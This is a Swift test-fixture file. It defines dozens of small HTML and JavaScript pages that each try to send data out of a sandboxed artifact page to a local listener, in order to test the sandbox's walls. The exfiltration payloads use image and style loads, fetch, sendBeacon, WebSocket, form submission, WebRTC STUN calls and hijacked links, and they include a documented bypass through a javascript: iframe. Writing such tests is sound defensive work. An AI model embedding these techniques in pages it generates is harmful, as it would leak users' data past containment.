// Made-up pages that try to send something out, for the test of the walls
// round an artifact's page. Most are held by more than one wall. `TO` stands for the
// listener's address, `HOST` and `PORT` for its parts, and `RTC(w)` for a
// try at WebRTC with the names found in the window `w`.

import Foundation

/// One page that tries to get out.
struct WayOut: Sendable, CustomStringConvertible {
    let name: String
    let body: String
    /// Whether it needs a press in the middle of the page.
    var pressed = false

    var description: String { name }
}

/// Ways that work by themselves.
let waysByThemselves = [
    WayOut(name: "a picture", body: "<img src='TO'>"),
    WayOut(name: "a style", body: "<style>@import 'TO';</style><p>a"),
    WayOut(name: "a background", body: "<style>p{background:url('TO')}</style><p>a"),
    WayOut(name: "a script", body: "<script src='TO'></script>"),
    WayOut(name: "a fetch", body: "<script>fetch('TO').catch(() => {})</script>"),
    WayOut(
        name: "a beacon", body: "<script>navigator.sendBeacon('TO', 'secret')</script>"),
    WayOut(name: "a socket", body: "<script>new WebSocket('ws://HOST:PORT/')</script>"),
    WayOut(name: "a sound", body: "<audio src='TO' autoplay></audio>"),
    WayOut(name: "a warm-up", body: "<link rel=preconnect href='TO'>"),
    WayOut(name: "a frame", body: "<iframe src='TO'></iframe>"),
    WayOut(
        name: "a form",
        body: "<form id=f action='TO'><input name=a value=secret></form>"
            + "<script>f.requestSubmit()</script>"),
    WayOut(name: "a refresh", body: "<meta http-equiv=refresh content='0;url=TO'>"),
    WayOut(name: "leaving", body: "<script>location.href = 'TO'</script>"),
    WayOut(
        name: "a page written anew",
        body: """
            <script>setTimeout(() => {
                document.open()
                document.write("<img src='TO'>")
                document.close()
            }, 50)</script>
            """),
    WayOut(
        name: "a worker",
        body: """
            <script>new Worker(URL.createObjectURL(
                new Blob(["fetch('TO').catch(() => {})"], {type: 'text/javascript'})))</script>
            """),
    WayOut(name: "WebRTC", body: "<script>RTC(window)</script>"),
    WayOut(
        name: "WebRTC from a frame",
        body: "<iframe id=f></iframe><script>RTC(f.contentWindow)</script>"),
    // This one got past the script that takes WebRTC's names away.
    WayOut(
        name: "WebRTC from a javascript: frame",
        body: """
            <script>
            window.found = w => { try { RTC(w) } catch (error) {} }
            const frame = document.createElement('iframe')
            frame.src = 'javascript:parent.found(window)'
            document.documentElement.append(frame)
            </script>
            """),
]

private let wholePage = "style='position:fixed;inset:0;font-size:90px'"

/// Ways that need a press. WebKit connects to a link's address as the mouse
/// goes down, before the app is asked whether the page may leave.
let waysByAPress = [
    WayOut(name: "a link", body: "<a href='TO' \(wholePage)>press me press me</a>"),
    WayOut(
        name: "a link to a new window",
        body: "<a href='TO' target=_blank \(wholePage)>press me press me</a>"),
    WayOut(
        name: "a link to a download",
        body: "<a href='TO' download=a.txt \(wholePage)>press me press me</a>"),
    WayOut(
        name: "a link swapped under the press",
        body: """
            <a id=a href='#a' \(wholePage)>press me press me</a>
            <script>
            a.addEventListener('mouseup', () => { a.href = 'TO' })
            a.addEventListener('click', () => { a.href = 'TO' })
            </script>
            """),
    WayOut(
        name: "a link the page can't be asked about",
        body: """
            <div id=h style='position:fixed;inset:0'></div>
            <script>h.attachShadow({mode: 'closed'}).innerHTML =
                "<a href='TO' \(wholePage)>press me</a>"
            </script>
            """),
].map { WayOut(name: $0.name, body: $0.body, pressed: true) }

extension WayOut {
    /// The page's text, aimed at the listener.
    func aimed(at port: UInt16) -> String {
        let webRTC = """
            (w => {
                const Peer = w.RTCPeerConnection || w.webkitRTCPeerConnection
                const peer = new Peer({iceServers: [{urls: 'stun:HOST:PORT'}]})
                peer.createDataChannel('a')
                peer.createOffer().then(offer => peer.setLocalDescription(offer))
            })(
            """
        return "<body>"
            + body.replacingOccurrences(of: "RTC(", with: webRTC)
            .replacingOccurrences(of: "TO", with: "http://HOST:PORT/x")
            .replacingOccurrences(of: "HOST", with: "127.0.0.1")
            .replacingOccurrences(of: "PORT", with: String(port))
            + "<script>addEventListener('mousedown', () => { window.pressed = true }, true)</script>"
    }
}
